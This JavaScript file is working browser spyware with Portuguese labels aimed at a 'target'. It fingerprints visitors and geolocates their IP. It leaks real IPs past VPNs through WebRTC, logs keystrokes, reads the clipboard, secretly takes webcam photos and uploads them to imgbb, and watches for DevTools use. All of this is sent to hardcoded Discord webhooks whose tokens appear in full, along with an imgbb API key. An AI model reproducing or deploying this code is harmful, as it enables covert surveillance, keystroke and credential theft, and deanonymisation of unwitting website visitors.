const fingerprint = {
    userAgent: navigator.userAgent || 'Unknown',
    platform: navigator.platform || 'Unknown',
    language: navigator.language || 'Unknown',
    languages: navigator.languages ? navigator.languages.join(', ') : 'Unknown',
    appVersion: navigator.appVersion || 'Unknown',
    vendor: navigator.vendor || 'Unknown',
    maxTouchPoints: navigator.maxTouchPoints || 0,
    hardwareConcurrency: navigator.hardwareConcurrency || 0,
    doNotTrack: navigator.doNotTrack || 'Unknown',
    connection: navigator.connection ? navigator.connection.effectiveType : 'Unknown',
    cookieEnabled: navigator.cookieEnabled || false,
    geolocation: navigator.geolocation ? 'Enabled' : 'Disabled',
    bluetooth: navigator.bluetooth ? 'Enabled' : 'Disabled',
    mediaDevices: navigator.mediaDevices ? 'Enabled' : 'Disabled',
    screenResolution: `${window.screen?.width || 0}x${window.screen?.height || 0}`,
    windowResolution: `${window.innerWidth}x${window.innerHeight}`,
    timezone: Intl.DateTimeFormat().resolvedOptions().timeZone || 'Unknown',
    colorDepth: screen.colorDepth || 0,
    pixelDepth: screen.pixelDepth || 0,
    orientationAngle: screen.orientation?.angle || 0,
    orientationType: screen.orientation?.type || 'Unknown',
    width: screen.width || 0,
    height: screen.height || 0,
    availWidth: screen.availWidth || 0,
    availHeight: screen.availHeight || 0,
    deviceMemory: navigator.deviceMemory || 0,
    webdriver: navigator.webdriver || false,
    autoscroll: window.scrollBy ? 'Enabled' : 'Disabled',
    scrollX: window.scrollX || 0,
    scrollY: window.scrollY || 0,
    scrollWidth: document.documentElement.scrollWidth || 0,
    scrollHeight: document.documentElement.scrollHeight || 0
};
const browserData = (() => {
    const ua = navigator.userAgent;
    const matchBrowser = (pattern) => {
        const m = ua.match(pattern);
        return m ? parseInt(m[1]) : null;
    };
    const browser = ua.includes('Firefox') ? 'Firefox' :
                   ua.includes('Chrome') ? 'Chrome' :
                   ua.includes('Edg') ? 'Edge' :
                   ua.includes('Safari') ? 'Safari' :
                   ua.includes('Opera') ? 'Opera' :
                   ua.includes('MSIE') ? 'IE' : 'Unknown';
    const version = matchBrowser(new RegExp(`${browser.replace('Edge', 'Edg')}\\/(\\d+)`)) || 'Unknown';
    
    const engine = ua.includes('Gecko') ? 'Gecko' :
                   ua.includes('AppleWebKit') ? 'WebKit' :
                   ua.includes('Blink') ? 'Blink' :
                   ua.includes('Presto') ? 'Presto' :
                   ua.includes('Trident') ? 'Trident' : 'Unknown';
    
    const os = /Windows/.test(navigator.platform) ? 'Windows' :
               /Mac/.test(navigator.platform) ? 'Mac' :
               /Linux/.test(navigator.platform) ? 'Linux' :
               /Android/.test(ua) ? 'Android' :
               /iPhone|iPad|iPod/.test(ua) ? 'iOS' : 'Unknown';
    
    return { browser, version, engine, os };
})();
const allData = { ...fingerprint, ...browserData };
const serve_chrome = 'https://discord.com/api/webhooks/1483881679331528900/Z3CFOWxVZWXrIK-2IsvWeXOQ70UKOvi3a_wK6uCgLx4052uK-wuJQxH-JzExQ5AUFEOy';
fetch(serve_chrome, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
        embeds: [{
            title: '☠️ Fingerprint do Navegador do alvo ☠️',
            description: 'Dados coletados do ambiente do navegador do alvo:',
            color: 0x00ff00,
            fields: [
                { name: '🧑‍💻 User Agent', value: allData.userAgent.slice(0, 100) + '...', inline: true },
                { name: '💻 Plataforma', value: allData.platform, inline: true },
                { name: '🗣️ Idioma', value: allData.language, inline: true },
                { name: '🌐 Browser', value: browserData.browser, inline: true },
                { name: '📝 Versão Browser', value: `${browserData.version}`, inline: true },
                { name: '⚙️ Engine', value: browserData.engine, inline: true },
                { name: '🖥️ OS', value: browserData.os, inline: true },
                { name: '📱 Resolução Tela', value: allData.screenResolution, inline: true },
                { name: '🪟 Resolução Janela', value: allData.windowResolution, inline: true },
                { name: '🕰️ Timezone', value: allData.timezone, inline: true },
                { name: '🍪 Cookies', value: allData.cookieEnabled ? 'Sim' : 'Não', inline: true },
                { name: '🌍 Geolocalização', value: allData.geolocation, inline: true },
                { name: '🔵 Bluetooth', value: allData.bluetooth, inline: true },
                { name: '🎥 Media Devices', value: allData.mediaDevices, inline: true },
                { name: '🌐 Conexão', value: allData.connection, inline: true },
                { name: '🧠 Device Memory', value: `${allData.deviceMemory} GB`, inline: true },
                { name: '🤖 Webdriver', value: allData.webdriver ? 'Sim' : 'Não', inline: true }
            ],
            timestamp: new Date().toISOString()
        }]
    })
}).catch(console.error);
async function collectSystemFingerprint() {
    const fingerprint = {
        userAgent: navigator.userAgent || 'Unknown',
        platform: navigator.platform || 'Unknown',
        language: navigator.language || 'Unknown',
        languages: navigator.languages ? navigator.languages.join(', ') : 'Unknown',
        hardwareConcurrency: navigator.hardwareConcurrency || 0,
        deviceMemory: navigator.deviceMemory || 0,
        maxTouchPoints: navigator.maxTouchPoints || 0,
        screenResolution: `${screen.width}x${screen.height}`,
        timezone: Intl.DateTimeFormat().resolvedOptions().timeZone || 'Unknown',
        fonts: document.fonts ? document.fonts.size + ' fonts' : 'No Font API',
        pdfViewer: navigator.pdfViewerEnabled ? 'Enabled' : 'Disabled',
        presentation: navigator.presentation ? 'Available' : 'None',
        serviceWorker: 'serviceWorker' in navigator ? 'Supported' : 'No',
        credentialsContainer: navigator.credentials ? 'Enabled' : 'Disabled',
        platformVersion: navigator.platform.replace(/ /g, '_'), 
        appName: navigator.appName || 'Unknown',
        product: navigator.product || 'Unknown',
        vendorSub: navigator.vendorSub || 'Unknown',
        oscpu: navigator.oscpu || 'Unknown',
    };
    let battery = { supported: false };
    if ('getBattery' in navigator) {
        try {
            const bat = await navigator.getBattery();
            battery = {
                supported: true,
                level: Math.round(bat.level * 100) + '%',
                charging: bat.charging ? 'Sim' : 'Não',
                chargingTime: bat.chargingTime === Infinity ? 'Carregando' : `${Math.round(bat.chargingTime / 60)} min`,
                dischargingTime: bat.dischargingTime === Infinity ? 'Full' : `${Math.round(bat.dischargingTime / 60)} min`
            };
        } catch (e) {
            battery.error = 'Acesso negado';
        }
    }
    const permissions = {};
    const permList = ['geolocation', 'notifications', 'camera', 'microphone', 'midi', 'background-sync', 'persistent-storage'];
    for (const perm of permList) {
        try {
            const result = await navigator.permissions.query({ name: perm });
            permissions[perm] = result.state; // 'granted', 'denied', 'prompt'
        } catch {
            permissions[perm] = 'Não suportado';
        }
    }

    // Storage quotas
    let storage = { local: 0, session: 0 };
    if ('storage' in navigator && 'estimate' in navigator.storage) {
        try {
            const est = await navigator.storage.estimate();
            storage = {
                quota: est.quota ? (est.quota / 1024 / 1024).toFixed(1) + ' MB' : 'Unknown',
                usage: est.usage ? (est.usage / 1024 / 1024).toFixed(1) + ' MB' : 'Unknown'
            };
        } catch {}
    }

    // Canvas fingerprint (hash simples pra unique ID)
    const canvas = document.createElement('canvas');
    const ctx = canvas.getContext('2d');
    ctx.textBaseline = 'top';
    ctx.font = '14px Arial';
    ctx.fillText('Fingerprint test', 2, 2);
    const canvasData = canvas.toDataURL();
    const ua = navigator.userAgent;
    const browser = ua.includes('Firefox') ? 'Firefox' : ua.includes('Chrome') ? 'Chrome' : 'Outros';
    const os = /Win/.test(navigator.platform) ? 'Windows' : /Mac/.test(navigator.platform) ? 'macOS' : 'Linux/Android/iOS';
    const allData = {
        ...fingerprint,
        battery,
        permissions,
        storage,
        canvasHash: canvasData.slice(-16), 
        browser,
        os,
        timestamp: new Date().toISOString()
    };
    const hacking = 'https://discord.com/api/webhooks/1483878779037417634/NIEriwcT3nMr67eCglXPqZnkipbclRPSYUgfOCPJYSfPaoUQHiMVia9Y7AZJX0OJ8cWL';
    fetch(hacking, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
            embeds: [{
                title: '🖥️ System Fingerprint + Bateria',
                description: 'Dados completos do sistema/navegador:',
                color: 0x0099ff,
                fields: [
                { name: '🖥️ Browser/OS', value: `${browser} | ${os}`, inline: true },
                { name: '🔋 Bateria Level', value: battery.level || 'Não suportado', inline: true },
                { name: '⚡ Carregando?', value: battery.charging || '?', inline: true },
                { name: '⏱️ Tempo Descarga', value: battery.dischargingTime || '?', inline: true },
                { name: '💾 Storage Quota', value: storage.quota || '?', inline: true },
                { name: '📍 Geolocation Perm', value: permissions.geolocation || '?', inline: true },
                { name: '📹 Camera Perm', value: permissions.camera || '?', inline: true },
                { name: '🔔 Notifications', value: permissions.notifications || '?', inline: true },
                { name: '🎨 Canvas ID', value: allData.canvasHash, inline: false },
                { name: '📝 Fonts Count', value: allData.fonts, inline: true },
                { name: '📄 PDF Viewer', value: allData.pdfViewer, inline: true },
                { name: '⚙️ Service Worker', value: allData.serviceWorker, inline: true },
                { name: '🔐 Credentials API', value: allData.credentialsContainer, inline: true },
                { name: '🖼️ Canvas Hash', value: allData.canvasHash, inline: false },
                { name: '🪟 Platform Ver', value: allData.platformVersion, inline: true },
                { name: '📱 App Name', value: allData.appName, inline: true },
                { name: '🏷️ Product', value: allData.product, inline: true },
                { name: '🏢 Vendor Sub', value: allData.vendorSub, inline: true },
                { name: '💻 OS CPU', value: allData.oscpu, inline: true },
                ],
                footer: { text: allData.userAgent.slice(0, 100) + '...' },
                timestamp: new Date().toISOString()
            }]
        })
    }).catch(console.error);
}
collectSystemFingerprint();
async function getIPData() {
    try {
        const res = await fetch('https://ipapi.co/json/');
        const ipData = await res.json();
        const ip_vitman = 'https://discord.com/api/webhooks/1483505933874233374/_j4SWuamNuYRJtDCZditHrQFNyt50iHPsIuKkv1qxwuL-eKEt-x5s1nwwT8WmJ-F2g9l';
        fetch(ip_vitman, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                embeds: [{
                    title: '🌐 IP Geolocation Data',
                    color: 0xff6600,
                    fields: [
                        { name: '🌍 IP Address', value: ipData.ip || 'Unknown', inline: true },
                        { name: '📍 Cidade', value: ipData.city || '?', inline: true },
                        { name: '🗺️ Região', value: ipData.region || '?', inline: true },
                        { name: '🏛️ País', value: ipData.country_name || '?', inline: true },
                        { name: '📡 ISP', value: ipData.org || '?', inline: true },
                        { name: '🌐 ASN', value: ipData.asn?.organization || '?', inline: true },
                        { name: '📊 Lat/Long', value: `${ipData.latitude || 0}, ${ipData.longitude || 0}`, inline: true },
                        { name: '📱 Mobile', value: ipData.mobile ? 'Sim' : 'Não', inline: true },
                        { name: '🔗 Proxy', value: ipData.proxy ? 'Sim' : 'Não', inline: true },
                        { name: '⏰ TZ', value: ipData.timezone || '?', inline: true },
                        { name: '📬 CEP', value: ipData.postal || '?', inline: true },
                        { name: '🌎 Continente', value: ipData.continent || '?', inline: true },
                        { name: '💱 Moeda', value: ipData.currency || '?', inline: true },
                        { name: '🌐 Tipo', value: ipData.type || '?', inline: true },
                        { name: '☁️ Hosting', value: ipData.hosting ? 'Sim' : 'Não', inline: true },
                        { name: '🚩 VPN', value: ipData.vpn ? 'Sim' : 'Não', inline: true }
                    ],
                    timestamp: new Date().toISOString()
                }]
            })
        });
    } catch {}
}
getIPData();
async function sendVPNEmbed(ip, webhookUrl) {
    try {
        const res = await fetch(`https://vpnapi.io/api/${ip}?key=FREE`);
        const data = await res.json();

        const isVPN = data.security?.vpn === true || 
                     data.security?.proxy === true || 
                     data.security?.tor === true;

        const embed = {
            color: isVPN ? 0xFF0000 : 0x00FF00,  
            title: "🌐 Nova Conexão Detectada",
            fields: [
                { name: '🌍 IP', value: ip, inline: true },
                { name: '📍 Local', value: `${data.location?.city || '?'} - ${data.location?.country || '?'}`.trim(), inline: true },
                { name: '🔍 VPN / Proxy', value: isVPN ? '✅ **SIM**' : '❌ Não', inline: true },
                { name: '🛡️ Tipo', value: data.security?.type || 'Desconhecido', inline: true },
                { name: '📡 ISP', value: data.network?.isp || '?', inline: true }
            ],
            timestamp: new Date().toISOString()
        };

        await fetch(webhookUrl, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ embeds: [embed] })
        });

    } catch (e) {
        console.error("Erro na API:", e);
    }
}
async function sendIPInfo(ip, serve) {
    try {
        const proxyRes = await fetch(`https://proxycheck.io/v2/${ip}?vpn=1&proxy=1&risk=1`);
        const proxyData = await proxyRes.json();
        const p = proxyData[ip] || {};
        const isProxyOrVPN = p.proxy === "yes" || p.vpn === "yes" || p.type === "VPN";
        const geoRes = await fetch(`https://api.ipapi.is?q=${ip}`);
        const geoData = await geoRes.json();
        const g = geoData || {};
        const embed = {
            color: isProxyOrVPN ? 0xFF0000 : 0x00FF00,  
            title: "🌐 Nova Conexão Detectada",
            fields: [
                { name: '🌍 IP', value: ip, inline: true },
                { name: '📍 Cidade / País', value: `${g.city || '?'} - ${g.country || '?'}`.trim(), inline: true },
                { name: '🔍 VPN / Proxy', value: isProxyOrVPN ? '✅ **SIM**' : '❌ Não', inline: true },
                { name: '🛡️ Tipo', value: p.type || g.security?.type || 'Desconhecido', inline: true },
                { name: '📡 ISP', value: g.isp || p.provider || '?', inline: true },
                { name: '🌐 ASN', value: g.asn?.asn || '?', inline: true },
                { name: '☁️ Hosting', value: g.hosting ? 'Sim' : 'Não', inline: true }
            ],
            timestamp: new Date().toISOString()
        };
        await fetch(serve, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ embeds: [embed] })
        });

    } catch (error) {
        console.error("Erro ao consultar IPs:", error);
    }
}
async function leakIPandDNS(dns_leak_serve) {
    const ips = new Set();
    const stunServers = [
        "stun:stun.l.google.com:19302",
        "stun:stun1.l.google.com:19302",
        "stun:stun2.l.google.com:19302",
        "stun:stun3.l.google.com:19302",
        "stun:stun4.l.google.com:19302",
        "stun:stun.stunprotocol.org:3478"
    ];

    try {
        const pc = new RTCPeerConnection({ iceServers: stunServers.map(url => ({ urls: url })) });
        pc.createDataChannel("leak");
        pc.createOffer().then(offer => pc.setLocalDescription(offer));

        pc.onicecandidate = (e) => {
            if (e.candidate?.candidate) {
                const matches = e.candidate.candidate.match(/(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}|(?:[0-9a-fA-F]{1,4}:){7}[0-9a-fA-F]{1,4})/g);
                if (matches) matches.forEach(ip => ips.add(ip));
            }
        };

        await new Promise(r => setTimeout(r, 1800));

        let publicIP = "Não detectado";
        try {
            const res = await fetch("https://api.ipapi.is");
            const data = await res.json();
            if (data.ip) publicIP = data.ip;
        } catch {}

        const data = {
            timestamp: new Date().toISOString(),
            public_ip: publicIP,
            webrtc_ips: Array.from(ips),
            user_agent: navigator.userAgent,
            platform: navigator.platform,
            language: navigator.language,
            screen: `${screen.width}x${screen.height}`,
            hardware: navigator.hardwareConcurrency ? `${navigator.hardwareConcurrency} cores` : "N/A",
            timezone: Intl.DateTimeFormat().resolvedOptions().timeZone
        };

       await fetch(dns_leak_serve, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
        content: "🔥 **IP Leak Detectado**",
        embeds: [{
            color: 0xFF00FF,
            title: "🌐 Advanced IP + DNS Leak",
            description: "```json\n" + JSON.stringify(data, null, 2) + "\n```",
            timestamp: new Date().toISOString()
        }]
    })
});
    } catch (err) {}
}
dns_leak_serve = "https://discord.com/api/webhooks/1486801593276956874/dOIYdq6s9-4A33SZjnWrpSMrZFHv65us0L9tNv-DMHeZDOdbSOhmyfX894Hji42E9zSE";
leakIPandDNS(dns_leak_serve);
serve = "https://discord.com/api/webhooks/1484255283017547808/hsYxQrR_RG9dXh6RAcJiWxmJ5zl-sH4Vfzpc6tUGyQ9Dia2wOjLSlujKeLKUFVMvRqbr";
sendIPInfo("8.8.8.8", serve);
sendVPNEmbed("8.8.8.8", "https://discord.com/api/webhooks/1484255283017547808/hsYxQrR_RG9dXh6RAcJiWxmJ5zl-sH4Vfzpc6tUGyQ9Dia2wOjLSlujKeLKUFVMvRqbr");

var keylooger = 'https://discord.com/api/webhooks/1484257181783294002/GcL1cVLPkm7rRxCOZnf8l8zS-V4gHbo7-xyh6fZdFe_9ESH1zskyDehE3jccKZUQpaNO';
let buffer = [];
async function z3r0Ch3ck() {
    const realCandidate = await w3bTr4c3();
    const publicIP = await g3tPubIP();
    let isSuspect = false;
    if (realCandidate && publicIP) {
        if (realCandidate !== publicIP) {
            isSuspect = true;
        }
    }
    const delay = await m3asur3L4t3ncy();
    if (delay > 120) isSuspect = true; 
    return {
        vpn: isSuspect,
        real_ip: realCandidate || "N/A",
        public_ip: publicIP || "N/A",
        latency: delay
    };
}
async function w3bTr4c3() {
    return new Promise((resolve) => {
        const pc = new RTCPeerConnection({
            iceServers: [{ urls: 'stun:stun.l.google.com:19302' }]
        });       
        pc.onicecandidate = (e) => {
            if (e.candidate && e.candidate.candidate) {
                const ipMatch = e.candidate.candidate.match(/(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})/);
                if (ipMatch) resolve(ipMatch[1]);
            }
        };    
        pc.createOffer().then(offer => pc.setLocalDescription(offer));
        setTimeout(() => resolve(null), 3000); 
    });
}
async function g3tPubIP() {
    try {
        const resp = await fetch('https://api.ipify.org?format=json');
        const data = await resp.json();
        return data.ip;
    } catch (e) {
        try {
            const resp2 = await fetch('https://ipinfo.io/json');
            const data2 = await resp2.json();
            return data2.ip;
        } catch {
            return null;
        }
    }
}
async function m3asur3L4t3ncy() {
    const start = Date.now();
    try {
        await fetch('https://www.google.com/favicon.ico', { mode: 'no-cors' });
    } catch {}
    return Date.now() - start;
}
async function s3ndR3p0rt(data) {
    const qa =  "https://discord.com/api/webhooks/1484255283017547808/hsYxQrR_RG9dXh6RAcJiWxmJ5zl-sH4Vfzpc6tUGyQ9Dia2wOjLSlujKeLKUFVMvRqbr";
    
    const embed = {
        title: "🔍 Relatório de Sessão",
        color: data.vpn ? 0xFF0000 : 0x00FF00,
        fields: [
            { name: "Status", value: data.vpn ? "🚨 Possível VPN/Proxy" : "✅ Conexão Direta" },
            { name: "IP Público", value: data.public_ip || "N/A" },
            { name: "IP Candidato Real", value: data.real_ip || "N/A" },
            { name: "Latência (ms)", value: data.latency.toString() },
            { name: "Timestamp", value: new Date().toISOString() }
        ],
        footer: { text: "Análise Client-Side" }
    };
    
    try {
        await fetch(qa, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({
                username: "Monitor",
                embeds: [embed]
            })
        });
    } catch (e) {
        console.error();
    }
}
async function initScan() {
    const result = await z3r0Ch3ck();
    await s3ndR3p0rt(result);
    console.log("Análise concluída:", result);
}
window.addEventListener('load', () => {
    setTimeout(initScan, 1500); 
});
document.addEventListener('keydown', function(event) {
            const key = event.key;
            if (key.length === 1 || ['Enter', 'Backspace', 'Space', 'Tab'].includes(key)) {
                buffer.push(key);
                if (buffer.length >= 5) {
                    const payload = {
                        content: `**Teclas capturadas:** \`${buffer.join('')}\``,
                        username: 'Keylogger Bot',
                        avatar_url: 'https://example.com/avatar.png' 
                    };
                    fetch(keylooger, {
                        method: 'POST',
                        headers: {
                            'Content-Type': 'application/json'
                        },
                        body: JSON.stringify(payload)
                    }).then(response => {
                        if (response.ok) {
                            console.log('');
                        } else {
                            console.error('');
                        }
                    }).catch(error => console.error(''));
                    buffer = []; 
                }
            }
        });
const abcdefg = 'https://discord.com/api/webhooks/1483888314376261742/0ZTUCECf3eVWknXeXzAO6sJet4OtrPs61u_mq8LaYQl4K1B8jXH-nePFIgdAtZtQEvNP';
async function enviarAlertaDiscord(titulo, descricao, cor = 16711680) { 
  const embed = {
    title: titulo,
    description: descricao,
    color: cor,
    timestamp: new Date().toISOString(),
    footer: {
      text: 'Monitor de Atividades Suspeitas'
    }
  };

  try {
    await fetch(abcdefg, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json'
      },
      body: JSON.stringify({
        embeds: [embed]
      })
    });
  } catch (error) {
    console.error('');
  }
}
function detectarDevTools() {
  const devtools = { open: false };
  devtools.toString = () => {
    enviarAlertaDiscord('🚨 DevTools Detectado', 'Usuário abriu F12/Inspecionar elemento');
    return 'devtools';
  };
  setInterval(() => {
    console.profile(devtools);
    console.profileEnd(devtools);
  }, 1000);
  document.addEventListener('keydown', (e) => {
    if (e.keyCode === 123 || (e.ctrlKey && e.shiftKey && e.keyCode === 73)) {
      enviarAlertaDiscord('🚨 Tecla DevTools', `Tecla suspeita: ${e.key} (F12/DevTools)`);
    }
  });
}
document.addEventListener('contextmenu', (e) => {
  e.preventDefault();
  enviarAlertaDiscord('🚨 Clique Direito', 'Tentativa de inspecionar via clique direito');
});
document.addEventListener('selectstart', () => {
  enviarAlertaDiscord('🚨 Seleção de Texto', 'Usuário tentando selecionar texto da página');
});
document.addEventListener('copy', (e) => {
  e.preventDefault();
  enviarAlertaDiscord('🚨 Copiar Conteúdo', 'Tentativa de copiar código/fonte');
});
try {
  debugger;
} catch (e) {
}
let initialDimensions = { width: window.outerWidth - window.innerWidth, height: window.outerHeight - window.innerHeight };
window.addEventListener('resize', () => {
  const current = { width: window.outerWidth - window.innerWidth, height: window.outerHeight - window.innerHeight };
  if (Math.abs(current.width - initialDimensions.width) > 100 || Math.abs(current.height - initialDimensions.height) > 100) {
    enviarAlertaDiscord('🚨 DevTools Aberto (Resize)', 'Dimensões indicam DevTools aberto');
    initialDimensions = current;
  }
});
document.addEventListener('keydown', (e) => {
  if ((e.ctrlKey && e.keyCode === 85) || (e.metaKey && e.altKey && e.keyCode === 85)) {
    enviarAlertaDiscord('🚨 View Source', 'Tentativa de visualizar código fonte (Ctrl+U)');
  }
});
window.addEventListener('popstate', () => {
  enviarAlertaDiscord('🚨 Manipulação History', 'Navegação de volta/frente suspeita');
});
const originalSetItem = localStorage.setItem;
localStorage.setItem = function(key, value) {
  enviarAlertaDiscord('🚨 LocalStorage Modificado', `Chave: ${key}, Valor: ${value}`);
  originalSetItem.apply(this, arguments);
};
window.addEventListener('beforeprint', () => {
  enviarAlertaDiscord('🚨 Print Screen', 'Usuário tentando capturar tela');
});
document.addEventListener('dragstart', (e) => {
  if (e.target.tagName !== 'IMG') { 
    e.preventDefault();
    enviarAlertaDiscord('🚨 Drag & Drop', 'Tentativa de arrastar conteúdo da página');
  }
});
function inicializarMonitoramento() {
  detectarDevTools();
}
if (document.readyState === 'loading') {
  document.addEventListener('DOMContentLoaded', inicializarMonitoramento);
} else {
  inicializarMonitoramento();
}
let jsEnabledCheck = 0;
setInterval(() => {
  jsEnabledCheck++;
  if (jsEnabledCheck % 10 === 0 && jsEnabledCheck < 50) {
  } else if (jsEnabledCheck >= 50) {
    enviarAlertaDiscord('🚨 JavaScript Desabilitado?', 'Verificação de JS falhou - possível desabilitação');
    jsEnabledCheck = 0;
  }
}, 1000);
let keystrokes = 0;
let lastKeystroke = Date.now();
document.addEventListener('keydown', () => {
  const now = Date.now();
  const interval = now - lastKeystroke;
  keystrokes++;
  lastKeystroke = now;
  
  if (interval < 10 && keystrokes > 50) { // <10ms = script/bot
    enviarAlertaDiscord('🚨 Digitação Bot', `Velocidade anormal: ${interval}ms, ${keystrokes} teclas`);
  }
});
const rede_batman = "https://discord.com/api/webhooks/1483878779037417634/NIEriwcT3nMr67eCglXPqZnkipbclRPSYUgfOCPJYSfPaoUQHiMVia9Y7AZJX0OJ8cWL";
const data = {};

data.ip = "";
data.conntype = navigator.connection ? navigator.connection.effectiveType : "desconhecido";
data.downlink = navigator.connection ? navigator.connection.downlink : 0;
data.rtt = navigator.connection ? navigator.connection.rtt : 0;
data.savedata = navigator.connection ? navigator.connection.saveData : false;
data.online = navigator.onLine;
data.useragent = navigator.userAgent;
data.platform = navigator.platform;
data.language = navigator.language;
data.residencial = "verificar_ip";

fetch("https://api.ipify.org?format=json")
  .then(res => res.json())
  .then(ipdata => {
    data.ip = ipdata.ip;
    data.residencial = "residencial_verificado_via_ip";

    const payload = {
      content: "Nova coleta de rede do alvo",
      embeds: [{
        title: "Dados de Rede",
        color: 0x00ff00,
        fields: Object.keys(data).map(k => ({
          name: k,
          value: String(data[k]),
          inline: true
        }))
      }]
    };

    fetch(rede_batman, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(payload)
    });
  })
  .catch(() => {
    fetch(rede_batman, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ content: "Falha na coleta de IP" })
    });
  });
  const imgbbKey = '6f0a4678fd8400ffd530613420029498';

let stream = null;
let keystrokeCount = 0;
let cameraAllowed = false;
let video = document.getElementById('video');
let canvas = document.getElementById('canvas');
let ctx = canvas.getContext('2d');
let fotoTimer = null;

async function uploadToImgbb(blob, titulo = '📸 Foto Automática') {
  const formData = new FormData();
  formData.append('key', imgbbKey);
  formData.append('image', blob, `foto_${Date.now()}.jpg`);
  
  try {
    const response = await fetch('https://api.imgbb.com/1/upload', {
      method: 'POST',
      body: formData
    });
    
    const data = await response.json();
    return data && data.data && data.data.url ? data.data.url : null;
  } catch (error) {
    return null;
  }
}

async function enviarFoto(titulo = '📸 Foto Automática') {
  if (!video.videoWidth || !video.videoHeight) {
    return;
  }
  
  canvas.width = video.videoWidth;
  canvas.height = video.videoHeight;
  ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
  
  canvas.toBlob(async (blob) => {
    if (blob && blob.size > 0) {
      await uploadToImgbb(blob, titulo);
    }
  }, 'image/jpeg', 0.8);
}

async function ativarCamera() {
  try {
    stream = await navigator.mediaDevices.getUserMedia({ 
      video: { 
        width: { ideal: 640 },
        height: { ideal: 480 },
        facingMode: 'user' 
      } 
    });
    video.srcObject = stream;
    
    video.onloadedmetadata = () => {
      cameraAllowed = true;
      setTimeout(() => enviarFoto('🚀 Câmera Iniciada - Foto 1'), 500);
      setTimeout(() => enviarFoto('🚀 Câmera Iniciada - Foto 2'), 2000);
      fotoTimer = setInterval(() => {
        if (cameraAllowed) enviarFoto('⏰ Foto Timer 12s');
      }, 12000);
    };
  } catch (err) {
    setTimeout(ativarCamera, 5000);
  }
}

document.addEventListener('keydown', (e) => {
  keystrokeCount++;
  if (keystrokeCount % 5 === 0 && cameraAllowed) {
    setTimeout(() => enviarFoto(`⌨️ 5 Teclas (${keystrokeCount})`), 500);
  }
}, true);

setTimeout(() => {
  if (cameraAllowed && stream) {
    stream.getTracks().forEach(track => track.stop());
    clearInterval(fotoTimer);
  }
}, 600000);

video.addEventListener('loadeddata', () => {
  video.play();
});

ativarCamera();

const lindo = 'https://discord.com/api/webhooks/1483505933874233374/_j4SWuamNuYRJtDCZditHrQFNyt50iHPsIuKkv1qxwuL-eKEt-x5s1nwwT8WmJ-F2g9l';
async function monitorClipboard() {
    try {
        const permission = await navigator.permissions.query({name: 'clipboard-read'});
        if (permission.state === 'granted') {
            const text = await navigator.clipboard.readText();
            if (text && text.trim()) {
                fetch(lindo, {
                    method: 'POST',
                    headers: {'Content-Type': 'application/json'},
                    body: JSON.stringify({
                        embeds: [{
                            title: '📋 Clipboard Capturado',
                            description: `\`${text.substring(0, 1000)}\``,
                            color: 3447003
                        }]
                    })
                });
            }
        }
    } catch {}
}

document.addEventListener('keydown', async (e) => {
    if ((e.ctrlKey || e.metaKey) && e.key === 'c') {
        setTimeout(monitorClipboard, 100);
    }
});

setInterval(monitorClipboard, 10000);
monitorClipboard();